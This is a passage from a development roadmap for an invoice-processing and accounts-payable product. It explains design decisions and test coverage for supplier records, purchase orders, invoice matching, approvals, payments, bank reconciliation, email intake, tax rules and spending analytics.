- **[x] P2.1 Supplier management** — done. Records create themselves: an
  uploaded invoice is attached to its supplier, creating one if the vendor is
  new. Matching is by tax ID first (government-issued and exact, so it outranks
  a name the scanner may have mangled), then by normalized name sharing
  `duplicates.normalize_supplier`, so "Acme Supplies Ltd." and "acme supplies
  limited" are one business. Where there is doubt the invoice is left
  unattached rather than guessed — attaching to the WRONG supplier is worse
  than leaving it, because the totals simply come out wrong and nothing looks
  broken.

  **Bank details are gated separately.** `suppliers:read` returns the record;
  `suppliers:bank:read` returns payment details, and unauthorized callers do
  not get the key at all rather than getting it empty — a nulled field still
  confirms the details exist. Changing them needs the bank permission even
  though the rest of the record only needs `suppliers:write`, and an extraction
  **never silently rewrites known bank details**: that is precisely the
  invoice-redirection fraud path.

  Totals are summed per currency, because one figure across mixed currencies is
  a meaningless number that looks authoritative. Suppliers are archived, never
  deleted — removing one would orphan financial history. Duplicate detection
  covers shared tax IDs and one name containing another.

  30 tests, weighted as much toward *not* matching as toward matching.
- **[x] P2.2 Purchase orders** — done. Create an order against a supplier, add
  line items with quantities, units, unit prices and per-line tax, set delivery
  dates and terms, attach files, submit for approval, and download it as a PDF
  to send. All eight statuses: draft, pending approval, approved, sent,
  partially received, fully received, closed, cancelled.

  Three rules carry the integrity of the whole module, and each is tested:

  1. **Totals are computed, never accepted.** `subtotal`, `tax_total` and
     `total` are derived from the line rows on every write, and a
     client-supplied total is discarded. A stored total that disagrees with its
     own lines is where both bugs and fraud hide, and it would silently poison
     P2.3 matching.
  2. **An approved order is immutable.** Commercial terms are editable in
     `draft` only — approval approves *specific amounts*, so editing afterwards
     would make the approval a signature on a document that no longer exists.
     To change an approved order you cancel it and raise another, which is how
     procurement works on paper. Orders under approval are locked too, or the
     approver reviews one set of numbers and authorizes another.
  3. **Nothing is deleted.** Cancelling is the strongest action available: an
     order that was approved is a record of money the organization committed to
     spend, and an invoice may still arrive against it.

  **Each line is rounded before the lines are summed.** Suppliers print
  per-line amounts to 2dp and total those, so rounding only at the end can
  differ by a cent — which would raise a false mismatch in P2.3 against a
  perfectly good invoice. Three lines of 0.335 total 1.02 here, not 1.01.

  **Approval is a separate capability from raising an order**
  (`approvals:act`, not `purchase_orders:write`), and `POST /status` explicitly
  refuses the approval transitions so the write permission cannot be used to
  self-authorize. On top of that, **you cannot approve an order you raised**
  where another approver exists — raising and authorizing the same commitment
  is the classic internal-control failure. The rule counts members holding
  `approvals:act`, not members, and relaxes for an organization where the actor
  is the only approver: refusing there would make approval impossible rather
  than safer.

  Lines are their own table, not JSON on the order, because P2.3 compares
  invoice lines against them and P2.4 tracks received quantities per line;
  stored as JSON, "how much of line 3 is outstanding?" stops being a question
  SQL can answer. `quantity_received` and `quantity_invoiced` ship unused so
  the goods-receipt and matching work needs no migration over live orders.

  Numbering is `PO-0001` per organization, derived from the highest existing
  number rather than a counter column so it survives imports and cancellations;
  an organization's own scheme is honoured instead if supplied. Two
  simultaneous creates can collide, and the unique constraint catches it and
  retries — cheaper and safer than locking a counter on every write.

  Attachments stay addable after approval, unlike edits: they are evidence
  *about* the order rather than terms *of* it. The client's filename never
  reaches the filesystem path.

  The per-line amount column is the **net** amount, so it adds up to the
  Subtotal printed beneath it and Subtotal + Tax = Total. Showing tax-inclusive
  line amounts above a "Subtotal" label — which the first draft did — produces
  a document whose own columns disagree, and that is the first thing anyone
  checking it notices. There is a test asserting the table foots.

  The PDF (reportlab, isolated in `po_pdf.py`) labels anything unapproved
  **"NOT YET APPROVED"** and footers it as "not an authorization to supply" —
  printing a draft that reads as approved is how an unapproved commitment
  becomes a real one. A server that has not been rebuilt since this landed
  answers 503 with a clear message rather than a 500 traceback.

  The frontend asks the server what the member may do rather than deriving it
  from the role: `/api/auth/me` returns the permission list, and `can()` in
  `auth.jsx` gates the controls. A copy of the role table in the client would
  drift from `roles.py`, and the drift would show up either as a button that
  403s or — worse — as a control the server allows that the UI has silently
  hidden. The lifecycle buttons likewise come from the server's `nextStatuses`
  rather than a second copy of the state machine. The draft line editor shows a
  running total explicitly labelled an **estimate**; the server's figures
  replace it on save, because an unlabelled total computed in the browser is a
  second opinion about money.

  108 tests, plus 4 on the permission payload the client gates on.
- **[x] P2.3 Invoice-to-PO matching** — `po_matching.py`,
  `routes/match_routes.py`, `models.MatchingSettings` / `models.InvoiceMatch`,
  migration `c84259e07149`. Frontend: `pages/InvoiceMatching.jsx`,
  `components/dashboard/PoMatchPanel.jsx`, `components/dashboard/MatchStatus.jsx`,
  plus an "Invoices against this order" section on the order page.

  The oldest control in accounts payable: do not pay for something nobody
  ordered, and do not pay more than was agreed. Four rules shape the module.

  1. **Findings are computed, never stored.** Every comparison is recomputed
     from the live document and the live order on each read, the way
     `validation.py` recomputes arithmetic. `InvoiceMatch.outcome` and the two
     counts beside it are a cache so an exception list can filter in SQL, and
     they are refreshed on every recompute — correcting a misread price clears
     the exception immediately instead of leaving it open forever, and nothing
     in the system is allowed to *act* on the cached columns.
  2. **A weak signal suggests; it never decides.** Only an exact PO number with
     a clean comparison links itself. Everything else waits for a person,
     because attaching an invoice to the wrong order corrupts the committed
     figure for *both* orders and nothing looks broken.
  3. **Blocking is not refusing.** A blocking finding means "must not be
     approved without a human override", and the override records who accepted
     it and why — in a mandatory note. Nothing is ever deleted, rejected or
     paid here. A supplier really can invoice a price change somebody agreed
     over the phone.
  4. **A finding names the numbers.** "invoiced at 125.00 a unit, ordered at
     100.00 (25.00 higher)" is actionable; "price mismatch" sends someone
     hunting through two documents.

  **Findings**, by what each means for a payment. Blocking: `po_not_found`,
  `po_cancelled`, `po_not_approved`, `supplier_mismatch`, `currency_mismatch`,
  `total_over_po`, `line_price_higher`, `line_over_quantity`,
  `line_not_on_po`. Review: `po_closed`, `no_po_reference`,
  `no_invoice_lines`, `line_tax_mismatch`, `total_above_order_prices`,
  `too_many_invoices`. Information: `line_price_lower`, `partial_invoice`,
  `lines_not_invoiced`.

  **Over-invoicing is caught across invoices, not just within one.** Each
  invoice is measured against what *remains* on the order — the order total
  less everything already confirmed against it — so two invoices that are each
  well inside the order but together bill more than was ordered are caught on
  the second. That is the version a single-document check misses entirely. Only
  **confirmed** matches consume an order's value: one bad auto-suggestion must
  not make every later invoice look like over-invoicing. And an invoice is
  excluded from its own "already invoiced" figure, without which re-reading a
  confirmed invoice would find the order's value consumed *by itself*.

  **Tolerances are configurable per organization and gated on
  `organization:settings`**, not on the permission the people who process
  invoices hold all day — widening a tolerance is precisely how you switch the
  control off. Each tolerance has both a percentage and an absolute bound, and
  a difference passes if it is inside **either**: 1% of a 50.00 line is 0.50,
  which flags ordinary rounding, while 1% of 5,000,000.00 is 50,000.00, which
  waves a real error through. Defaults allow two cents of rounding on price and
  total, and nothing at all on quantity — shipping more than was ordered is a
  commercial event somebody should see.

  **Line pairing is pure and deterministic**, ordered by how much evidence each
  signal carries: exact SKU, then exact description, then a SKU written inside
  the other side's description (which suppliers do constantly), then
  containment, then token coverage. Coverage is measured against the *shorter*
  description rather than as plain overlap, because suppliers abbreviate — the
  order says "Marine grease, lithium complex, 18kg pail" and the invoice says
  "Marine grease 18kg", and measured as overlap the words the invoice left out
  count against it. A floor on the overlap as well, so "red widget" does not
  pair with "red widget deluxe pro max edition". Being deterministic is what
  lets `quantity_invoiced` be a **cache with one writer**
  (`recompute_invoiced`) rather than a running total — an increment would drift
  the first time a match was rejected, an invoice deleted or a quantity
  corrected, and a silently wrong "invoiced to date" is worse than no column.

  Being invoiced is not being delivered, so nothing here moves an order's
  status; `partially_received` and `fully_received` stay P2.4's to set from
  goods receipts.

  **`is_blocked()` is the single question P2.5's approval engine will ask**, and
  the same field drives the screen, so the UI and approval cannot disagree
  about whether an invoice may be paid. An invoice citing an order that does
  not exist is blocking and is **never** rescued by the supplier-and-amount
  fallback: that fallback only runs where the invoice names no order at all,
  since offering a different order of the same value papers over a finding that
  needs a person. An organization with no purchase orders is told nothing about
  matching, so a customer using the product only for extraction does not start
  seeing "no PO reference" on every upload.

  The scan over an order's confirmed invoices is capped, and past the cap the
  comparison reports the figure as **incomplete** rather than returning a
  smaller one — understating what has been invoiced is the one direction this
  must never fail in, because it is what over-invoicing is measured against.

  Matching runs on upload after the supplier is attached, and like duplicate
  detection it never blocks the upload: the customer has already paid to
  process the document, and a matching failure must not be what loses it.

  115 tests.
- **[x] P2.4 Goods received + three-way matching** — `goods_receipts.py`,
  `routes/goods_receipt_routes.py`, `models.GoodsReceipt` /
  `models.GoodsReceiptLine`, migration `efde7fa89eb5`. Frontend:
  `components/dashboard/Deliveries.jsx` on the order page.

  The leg an order and an invoice cannot supply between them. Four rules.

  1. **Accepted is what counts.** `accepted = received − damaged − rejected`,
     and accepted is the only one of the four an invoice is ever measured
     against. You do not owe a supplier for goods you refused or for goods
     that arrived smashed, and a system that pays on "it turned up" pays for
     broken stock. Three counts rather than one, because they have three
     different consequences and the difference between "shipped 8" and
     "shipped 10, 2 broken" is what decides who pays.
  2. **Only a posted receipt counts.** A half-entered delivery note must not
     make an invoice payable — the same rule as an unconfirmed invoice match
     not consuming an order's value. Posting is a separate action, not a side
     effect of saving.
  3. **The order's totals are a cache with one writer.**
     `recompute_received` rewrites `quantity_received` and `quantity_accepted`
     from the posted receipts on every change. Incrementing would drift the
     first time a receipt was cancelled, and a silently wrong "received to
     date" is worse than no column. Same discipline as `recompute_invoiced`.
  4. **Nothing is deleted.** A receipt is an assertion somebody made about a
     physical event, and invoices may already have been matched against it.
     Cancelling gives the quantities back, which can re-block an invoice that
     was satisfied — correct, because the assertion has been withdrawn.

  **Three-way matching switches itself on** the first time an organization
  posts a receipt, rather than from a setting somebody has to find. Without
  that condition it would have to be off by default — a control nobody turns
  on — or on by default, which would have blocked every invoice in every
  organization that does not record deliveries the day it shipped. The test is
  "has this organization ever *posted* one" (`posted_at`, not current status),
  so cancelling the last receipt cannot quietly switch the control off, and a
  draft somebody is halfway through typing cannot switch it on.

  New findings, all blocking: `invoice_before_goods` (nothing recorded against
  the order), `line_not_received` (this line has nothing accepted),
  `line_over_receipt` (invoiced beyond what was accepted — the message
  distinguishes what arrived from what was accepted, which is the whole
  point). `requireGoodsReceipt` turns them off for an organization whose
  invoices legitimately arrive first.

  **Damaged goods do not complete an order.** "Fully received" means every
  line has at least as much *accepted* as was ordered; counting damaged stock
  toward completion would close an order the supplier still owes against. An
  approved order can receive without being marked sent — goods arriving is
  proof it reached the supplier, and refusing the delivery because nobody
  pressed "sent" would make the paperwork argue with the loading dock.

  Recording a delivery is gated on `goods_receipts:write`, which accountants
  deliberately do not hold: the person who is about to pay an invoice should
  not also be able to assert that the goods turned up.

  50 tests.

  **Also fixed here:** a latent bug in migration `8536b98e712a`, which added
  two `NOT NULL` columns to `extractions` with no `server_default`. That form
  of `ADD COLUMN` fails outright on PostgreSQL against a table with rows. It
  has never bitten — a fresh chain reaches it with the table empty, and every
  existing database is already past it — but a deploy onto a restored dump
  would have found it. `tests/test_migrations.py` now refuses the pattern, so
  it cannot come back; the P2.4 migration was written the same way by
  autogenerate and was caught by that test before it shipped.
- **[x] P2.5 Approval workflows** — `approvals.py`,
  `routes/approval_routes.py`, six models, migration `585afb383323`.

  Configuration, not code. Five rules.

  1. **One rule applies, not all of them.** The highest-priority match wins.
     Combining every match produces chains nobody can predict or explain, and
     a chain you cannot explain is one people route around. Conditions (amount
     range, currency, department, cost centre, project, category, supplier)
     are ANDed, and an unset condition does not constrain — so a rule with no
     conditions means "everything", which is how most organizations start.
  2. **The chain is materialized at submission.** Editing a rule never
     rewrites an approval in flight: the people who signed it signed a
     specific chain, and an audit trail that changes shape retrospectively is
     not an audit trail. There is a test for exactly this.
  3. **Levels are sequential; approvers within a level are not.** A director is
     not troubled by something their manager is going to reject.
     `requireAll` decides whether every approver at a level must sign or one
     is enough; where one is enough the rest are marked skipped rather than
     left in somebody's queue forever.
  4. **You cannot approve your own submission** — with the same escape hatch
     as the P2.2 rule, because an organization where the submitter is the only
     possible approver needs approval to be possible rather than merely safe.
  5. **Nothing is silently skipped.** A level whose approvers have all left
     leaves the request `stuck: true` rather than quietly satisfied.

  **An amount that cannot be read FAILS a threshold rather than passing it.**
  An unreadable total must not slip under a limit and skip approval.

  Delegation is date-bounded — an open-ended one is how a person quietly
  acquires everybody's authority long after the holiday it was created for —
  and is resolved **when a decision is made**, not when the chain was built,
  because going away *after* a request was raised is the case that actually
  happens. Both names stay on the record: "approved by Ada on behalf of Ben".
  You may delegate your own authority; an administrator may delegate anyone's.
  Nobody can grant themselves somebody else's signature.

  Writing rules is `organization:settings`, not `approvals:act`: letting
  approvers edit the thresholds that bind them would make the control
  decorative. Reading them is open to anyone who can see approvals, because
  somebody who cannot see why a thing reached them cannot judge whether it
  should have.

  **The chain cannot be bypassed.** With a workflow live, `POST /approve` and
  `POST /reject` on the order answer 409 `IN_WORKFLOW`. With no rule matching,
  the order keeps its pre-P2.5 single-approval behaviour exactly — which is
  what makes workflows additive rather than something every existing customer
  must configure before they can order anything. All 110 P2.2 tests still pass
  untouched.

  52 tests.
- **[x] P2.6 Payment tracking** — `payments.py`, `routes/payment_routes.py`,
  `models.SupplierPayment`, migration `1feba476d206`.

  **This product initiates no payments and holds no payment credentials.**
  Somebody pays an invoice through their bank and records here that they did.
  That boundary is deliberate: the moment software can move money out of a
  business it becomes the most valuable thing in the building to compromise,
  and every control around it would have to be an order of magnitude stronger
  than anything else here. A test asserts the module imports no HTTP client
  and no payment provider, because "architected for later integrations" is
  exactly how a product acquires the ability to move money without anybody
  deciding to.

  The position is **recomputed, never incremented** — the same discipline as
  `recompute_invoiced` and `recompute_received`, and for the same reason: a
  silently wrong "paid to date" is the figure that gets an invoice paid twice.
  Payments are voided, never deleted.

  States: unpaid, partially paid, paid, overdue, disputed. **Overdue outranks
  partially paid** (the useful question is "what is late", not "what is
  untouched") and **a dispute outranks everything** — an invoice somebody is
  arguing about must not sit quietly in overdue where a payment run sweeps it
  up. Overdue is the one state that changes without anybody touching anything,
  so it is refreshed when the payables list is read rather than by a scheduled
  job this deployment does not have.

  An **overpayment is recorded and flagged, not refused**: refusing to record
  money that has already left the bank account would make this ledger disagree
  with the bank, which is worse than a flagged overpayment. Outstanding never
  goes negative — an overpayment is a credit to chase, not a negative debt.

  35 tests.
- **[x] P2.7 Bank reconciliation** — `reconciliation.py`,
  `routes/reconciliation_routes.py`, three models, migration `fa82bac188b1`.

  Four rules.

  1. **The extraction pipeline is reused, not duplicated.** A statement
     already read by `statement_schema` imports straight from the stored
     payload. Re-parsing the same PDF with a second parser would produce two
     answers about one document, and they would drift.
  2. **Importing the same statement twice is harmless.** Every line carries a
     fingerprint, and duplicates are counted and reported rather than silently
     dropped — "I imported 200 lines and 198 appeared" is alarming unless the
     system says why. The fingerprint includes the row's **position**, because
     a bank really can issue two identical lines in a day and collapsing them
     would lose one.
  3. **A suggestion is not a reconciliation.** The engine proposes, a person
     confirms, and only a confirmed match reconciles anything.
  4. **Ignoring is explicit and reasoned**, so "unmatched" stays a short list
     of real problems rather than a wall people stop reading — and "ignored"
     does not become a way to hide one.

  CSV and Excel both go down one path: the workbook is rendered through the
  same reader, so the two formats cannot disagree about what a statement looks
  like. Column names are matched against the aliases banks actually use
  ("Value Date", "Particulars", "Withdrawals"), preamble rows above the header
  are skipped, and a single signed amount column is understood as well as
  separate debit/credit columns. **Day-first dates are tried before
  month-first**: a date read the wrong way round moves a transaction by months,
  which is far worse than failing to read it.

  `debit` and `credit` are stored as the statement presents them rather than
  collapsed into a signed amount, because which column a figure sits in is the
  bank's own assertion about direction — and **an inbound credit is never
  matched to a payment out**, or a refund reconciles as though it were the
  payment itself. One payment cannot reconcile two bank lines, or a duplicate
  bank payment matches the single payment record and the duplicate disappears.

  Matching is by reference (strongest: the string the payer typed, carried
  through by the bank), then amount plus date within five days, then amount
  with a description that shares a meaningful word, then amount alone. Bank
  boilerplate — BACS, CHAPS, REF, LTD — is stripped before descriptions are
  compared.

  36 tests.

- **[x] P2.1b Supplier bank-detail change alerts** — the brief asks to be
  notified when a supplier's bank details change (§2). Built as
  `bank_alerts.py`, the `supplier_bank_changes` table (migration
  `a1c5e83f02b7`), three endpoints on the supplier blueprint,
  `emails.send_bank_details_changed`, and
  `components/dashboard/BankChangeLog.jsx` (a history under the payment-details
  card, and an organization-wide banner on the supplier list). 25 tests in
  `tests/test_bank_alerts.py`.

  **Decisions worth keeping.**

  * *The record holds masked values, never the details.* `•••• 6789` is enough
    for a human to say "that is not the account we have always paid" and
    useless to anybody else. An audit table of every account number a supplier
    has ever had would be a second copy of the most valuable data in the
    product, in a table nobody put a permission on — so there is a test
    asserting the account number never appears in it, specifically to stop a
    later "make the audit trail more useful" change from creating one. The
    account *name* is shown in full, because "Acme Supplies Ltd" becoming
    "A Supplies Ltd" is the attack and masking it would hide the signal.
  * *Writing this closed a gap I had not expected.* `_fill_blanks` refuses to
    **change** bank details from a scan, which is the dangerous case — but it
    does **fill** them when the supplier record has none, and so does the
    create path. Those details were being established by a document with
    nobody choosing them and nobody told. That is arguably the alert that
    matters most, so it now raises one, attributed to the document rather than
    to a person (`source = "document"`, `changed_by_user_id` NULL) with
    different wording in the email: confirm these before paying anything.
  * *The alert is recorded in the transaction and sent after it.* A send is
    slow and can fail, and neither should be able to undo a change the user
    already made — so the row is written with the change, and
    `notify_pending` sweeps unsent rows afterwards. That is also what makes a
    provider outage delay the alert rather than lose it, and what lets the
    extraction worker notify without owning the transaction. Both callers use
    the one path.
  * *Told to the people who can see payment details*, derived from the
    permission rather than a list of role names, so changing who may see bank
    details changes who hears they moved. The person who made the change is
    not emailed about it: self-notification is noise, and noise is what makes
    people filter the alert that matters.
  * *Acknowledged, never dismissed*, with a name on it, and the history
    survives acknowledgement — "these details have changed four times this
    year" is a more interesting fact than any one of the four.
- **[x] P2.5b Approval workflows for invoices** — migration `2c03d209719a`,
  `routes/approval_routes.py` (invoice routing), `components/dashboard/
  InvoiceApproval.jsx`. Closes the gap between what brief §4 asked for
  ("Invoice Approval and Payment Control") and what P2.5 delivered, which was
  approvals for purchase orders.

  **Submitting is deliberate, not automatic.** Most documents a business
  processes need nobody's signature, and a queue that fills with every
  scanned receipt is a queue people stop reading. An invoice enters a
  workflow when somebody sends it, and only where a rule actually matches it.

  **An invoice inherits its order's department, cost centre and project.** It
  carries none of its own, and the department that committed the spend is the
  one that should authorize paying for it — the invoice is only the
  supplier's account of that commitment.

  **Matching gates approval.** An invoice whose figures disagree with its
  purchase order cannot be submitted: sending it would ask an approver to
  authorize a payment the system has already said must not be made. There is
  exactly one way to accept that disagreement — P2.3's override, itself gated
  on `approvals:act` — and a second route to the same outcome would be a way
  around a control rather than a shortcut through it. Accepting the
  discrepancy unblocks submission.

  **Paying an unapproved invoice is warned about, never refused.** The same
  reasoning as an overpayment: this product records what already happened at
  a bank, and a ledger that refuses to agree with the statement is useless
  for exactly the transactions that most need explaining — and would make
  P2.7 reconciliation impossible for them. The warning distinguishes never
  submitted, still pending, and outright rejected, because those are three
  different conversations. An invoice no rule covers is not warned about at
  all: warning there would train people to ignore the warning that matters.

  `Extraction.approval_state` is a cache with one writer
  (`refresh_invoice_state`), like `payment_state` before it. NULL means
  nobody submitted it, which is deliberately distinct from approved — an
  invoice nobody looked at and an invoice somebody signed must never look the
  same in a list of things that may be paid.

  28 tests.
- **[x] P2.8 Email invoice intake** — `email_intake.py`,
  `routes/inbound_routes.py`, three tables (migration `d5a91c3b7e68`),
  `pages/Inbox.jsx`, and two settings in `config.py`. 34 tests in
  `tests/test_email_intake.py`.

  **This is the only endpoint in the product that accepts work from outside
  the authenticated application**, which shaped every decision in it.

  * *It does not exist without a signing secret.* An unconfigured
    `INBOUND_EMAIL_SECRET` makes the route return 404, not 503 — an
    unauthenticated endpoint that creates documents must not be open because
    somebody forgot to set a variable, and "not configured" tells an
    unauthenticated caller something about the deployment.
  * *The signature is checked in constant time over the RAW body*, before the
    payload is looked at. Verifying a re-serialized payload compares against
    something the sender never signed, and the difference is a space after a
    colon.
  * *The address is unguessable AND the allow-list is the real control.* A
    random token means knowing a company exists does not tell you where to
    push documents into its books. But the address will leak — it gets
    forwarded, put in signatures, pasted into supplier portals — so the
    allow-list is what makes a leak cost a held message rather than an open
    upload endpoint. Both, not either. Rotation issues a new address and the
    old one stops routing immediately, which is the only thing that makes a
    leak fixable.
  * *A refused message returns 200 with a recorded outcome.* Delivery is
    at-least-once and providers retry on 5xx; retrying a message that was
    correctly refused achieves nothing but a growing queue at their end. A
    genuine fault still returns 500, so a message we failed to handle is
    retried while one we declined is not.
  * *Acceptance is idempotent on the provider's message id*, which is unique
    in the table. A duplicate set of invoices is a duplicate payment waiting
    to happen.
  * *Every message is recorded, refused ones included.* A rejected message
    that leaves no trace is indistinguishable from one that never arrived, and
    "we emailed it to you" is the most common thing a supplier says. The
    quarantine screen is the answer to that sentence.
  * *It is the same pipeline.* An accepted attachment becomes an `Extraction`
    on F4's queue exactly as an upload does — one per attachment, because a
    supplier emailing three invoices has sent three invoices and combining
    them would make one record that can only be approved or paid as a unit.
  * *The plan allowance still applies*, or an inbox is something to point a
    mailing list at. Over the allowance the message is HELD rather than
    refused: it is a real invoice from an allowed supplier and they will want
    it once the allowance resets, which is not true of anything else in
    quarantine.
  * *Releasing is honest about what it cannot do.* Attachments are never
    stored, so releasing a held message allows the sender and records who
    decided — it does not resurrect the documents, and both the API response
    and the screen say to ask the supplier to resend rather than leaving
    somebody waiting for invoices that will never appear.

  Default intake is **off**, and reading the settings screen creates the
  address without opening the inbox.
- **[x] P2.9 Tax rules: VAT and withholding tax** — the brief asks for
  configurable tax rules including Nigerian VAT and withholding-tax workflows
  (§7). Built as `tax.py`, `routes/tax_routes.py`, the `tax_settings` and
  `tax_rules` tables, eight columns on `extractions`, three on `suppliers`,
  `pages/Tax.jsx` and `components/dashboard/InvoiceTax.jsx`. Migration
  `7b41ca0e92d5`. 48 tests in `tests/test_tax.py`.

  **What it changed in P2.6.** Nigerian WHT is deducted *at source*: the buyer
  pays the supplier less than the invoice total and remits the difference. That
  broke an assumption running through payment tracking — that a settled invoice
  means `amount_paid >= total`. An invoice with 5% withheld is fully settled at
  95% paid, and before this the product would have shown it as permanently
  part-paid and gone on chasing a balance the supplier is never owed.
  `payments.settled()` is now `amount_paid + withholding_amount`, and
  `payment_state`, `outstanding` and the SQL in `payables_summary` all read it.
  The last of those is a separate code path and is where a change like this
  usually gets half-made, so it has its own test.

  **Decisions worth keeping.**

  * *Rules suggest; a person decides.* Nothing is withheld automatically. The
    rate depends on facts the invoice does not carry — the kind of supply,
    whether the supplier is a company or an individual, whether they hold an
    exemption — and a wrong deduction underpays a supplier who then has to be
    paid again and argued with. `GET` proposes, `POST` records a choice, and
    sending no rate is refused rather than taken as "use the suggestion":
    a client that forgot the field and somebody accepting the proposal look
    identical over the wire.
  * *VAT is checked, never recalculated.* The VAT on a purchase invoice is the
    supplier's assertion and their liability. Recomputing it would disagree
    with the document for legitimate reasons — exempt lines, zero-rated goods,
    an unregistered supplier — and then we would have to pick which to believe.
    The tolerance is deliberately loose, because a supplier rounding VAT per
    line differs from the same rate on the total and flagging that every time
    teaches people to ignore the check that catches a real error.
  * *The base excludes VAT by default.* Withholding applies to the value of the
    supply; the VAT on top is the revenue authority's money passing through the
    supplier, so withholding on the gross deducts tax on tax. Configurable,
    because jurisdictions differ.
  * *Deducting settles the supplier; remitting settles us.* Two obligations to
    two parties, tracked separately. Conflating them is how a business
    discovers during an audit that it deducted tax it never paid over, so the
    remittance list is deadline-aged and a remitted deduction can no longer be
    edited — that correction belongs in the next return.
  * *Nothing is hardcoded as law.* Nigeria's withholding rates changed while
    this was being built. Rates live in a per-organization table an
    administrator fills in, the UI offers 7.5% as a *suggestion* for VAT rather
    than a default, and the screen says outright that these are not a claim
    about what the law requires. A hardcoded rate would make the software wrong
    on a date nobody chose.
  * *Rules are deactivated, never deleted*, because invoices point at the rule
    they were withheld under and an audit asks why.
  * `approvals.invoice_facts` was moved out of `routes/approval_routes.py`:
    two unrelated subsystems now ask an invoice the same question (who must
    approve it, what tax to withhold from it), and two copies of that
    inheritance rule would have answered differently the first time either was
    edited.

**Phase 2 acceptance — met.** A business can run invoice → approval → payment
recording and reconcile against an imported bank statement, through the
product rather than through the API. The screens are
`pages/Approvals.jsx` (queue, rule builder, delegation), `pages/Payables.jsx`
(ledger, recording, disputes), `pages/Reconciliation.jsx` (import, match,
set aside) and `components/dashboard/Deliveries.jsx` on the order page, with
the live approval chain shown on the order itself.

Building the engine first and the screens second was deliberate: every rule
above is enforced server-side and tested there, and no screen re-derives a
figure or an authority decision the server has already made. `canAct` on an
approval, `blocked` on a match and the capability list behind every nav item
all come from the server — the client asks, it does not conclude.

A note on what the UI does NOT do: there is no bulk approve, no bulk payment
run and no "reconcile everything that looks right". Each is a one-click way to
wave through exactly the exceptions this phase exists to surface, and none of
them should be added without someone deciding that deliberately.

---

## Phase 3 — Mobile application

The technology recommendation is deferred until Phase 2 is stable. The backend is
a plain JSON API with JWT, so **React Native** is the lower-friction choice given
the team already works in React, with Flutter the alternative if native feel
matters more than code reuse. Decide at the time, not now.

Mobile consumes the **same APIs and business rules** — no financial logic is
reimplemented client-side.

- **[x] P3.0 Mobile-friendly web** — what the brief actually asks for (§7:
  "mobile-friendly document uploading and reviewing"). **Taken instead of
  P3.1–P3.6**, deliberately: they are a different product, the brief only
  requires this one, and every part of this is verifiable in this repository.

  **Uploading.** Camera capture on both uploaders — the dashboard workspace
  and the landing page's try-it-free. A separate hidden input carries
  `capture="environment"` rather than putting the attribute on the dropzone's
  own input, so "Choose file" still reaches the gallery and the file manager;
  putting it on the shared input would have taken the gallery away from
  everybody to give the camera to phones. The button appears on a coarse
  pointer rather than a matched user agent, because UA sniffing is wrong about
  tablets every few years. On a phone the landing page's heading changes to
  "Photograph an invoice", which is the thing a visitor holding a paper
  invoice can actually do.

  **Reviewing.** The history list — the screen the brief means by "reviewing"
  — was a 680px eight-column table in a horizontal scroller, which on a phone
  shows the vendor and hides the total, the status and every action. It now
  renders as one card per document below `md`, with the total and status where
  a thumb reaches and 40px controls instead of 32px. Both layouts are built
  from the same extracted pieces (`DocIdentity`, `StatusBadge`, `Checks`,
  `RowActions`) rather than two copies of the row: an eight-column table and a
  stacked card showing the same data is exactly where two renderings drift,
  because nobody reviews both on one screen.

  **What was already fine**, checked rather than assumed: the extraction
  review screen's split is `xl:grid-cols-2`, so it has always stacked on a
  phone — the roadmap's claim about it was stale. Approvals, payables and
  reconciliation were built card-first and contain no tables at all.

  **What was deliberately left.** The purchase-order line editor and the
  matching and reconciliation grids are still wide tables in scrollers.
  Editing twelve order lines or reconciling a bank statement is desk work; the
  brief asks for uploading and reviewing on a phone, and rebuilding those as
  card stacks would be effort spent on a workflow nobody will do standing up.
- **[ ] P3.1** Auth, registration, password reset, email verification, session
  and secure token handling, and organization switching that is strictly scoped.
- **[ ] P3.2** Camera and gallery capture, multi-page scanning, crop and rotate,
  preview, client-side compression, tolerance for poor lighting and skew.
- **[ ] P3.3** Extraction results: status, fields, supplier, totals, line items,
  validation and duplicate warnings, confidence, inline editing.
- **[ ] P3.4** Mobile review: document preview, edit, warnings, confirm, submit
  for approval.
- **[ ] P3.5** Push notifications (approval needed, approved, rejected, overdue,
  unusual activity) and in-app approve/reject with authentication and audit
  logging.
- **[ ] P3.6** Voice-assisted queries (speech-to-text and text-to-speech),
  enforcing exactly the same permissions as text queries.

---

## Phase 4 — Financial intelligence

- **[x] P4.1 Spending analytics** — totals by period, supplier, category,
  department, project and currency; tax spend; outstanding liabilities;
  interactive charts and filters. **All figures computed in SQL, never by an LLM.**
  Built as `analytics.py`, `routes/analytics_routes.py`, `pages/Insights.jsx`
  and `components/dashboard/Charts.jsx`. 26 tests in `tests/test_analytics.py`,
  shared with P4.3.

  **It needed a schema change.** "How much tax did we pay last quarter" could
  not be answered in SQL at all, because the subtotal and the VAT lived inside
  each document's JSON payload and only the headline total was a column. So
  `extractions.subtotal` and `extractions.tax_total` were added and
  `apply_headline_fields` now writes them, with migration `9d6f2ab7c418`
  backfilling existing rows from their payloads — tolerantly, because a
  migration that raises halfway through leaves a database nobody can reason
  about, so an unreadable payload is skipped and the columns stay NULL, which
  is what they mean. Verified against seeded rows in all five shapes: decimal
  strings, legacy JSON numbers, neither figure present, an unreadable payload,
  and a statement (which must stay NULL — a closing balance is not a supply).
  `tax.document_figures` prefers the columns and still falls back to the
  payload, so nothing regressed for rows the backfill skipped.

  **Decisions worth keeping.**

  * *No model touches a number here.* There is a test asserting the module
    imports nothing from the extraction path, in the same spirit as the one
    asserting `payments` cannot move money. A plausible-looking wrong total on
    a finance screen is worse than no screen, because somebody acts on it.
  * *Unassigned spend is shown, not hidden.* An invoice with no supplier, no
    matched order or an unreadable date gets its own row. Dropping it would
    make the breakdowns disagree with the monthly total, and a report that
    does not add up is one nobody believes again.
  * *Dates are strings and the comparisons respect that.* `invoice_date` and
    `due_date` hold what the document said. Rather than parse them in SQL —
    which differs by dialect — the boundaries are rendered as ISO strings in
    Python and compared lexically, which is exact for ISO dates and matches
    nothing else, so a junk date is excluded rather than guessed at.
  * *Spend is keyed on the invoice date, not the upload date*, because the
    question is when the spend happened.
  * *Receipts are not spend.* A receipt is usually money already gone, not a
    liability, and counting both double-counts anything that arrives as both.
- **[x] P4.2 Supplier performance** — `supplier_performance.py`,
  `routes/performance_routes.py`,
  `components/dashboard/SupplierScorecard.jsx` on the supplier page, and a
  league table on the insights screen. 32 tests in
  `tests/test_supplier_performance.py`.

  **Decisions worth keeping.**

  * *The scorecard grades us too, deliberately.* Days-to-pay is measured from
    our own due date to the date the settling payment actually left, and
    reported in the same card as the supplier's figures - with a note that
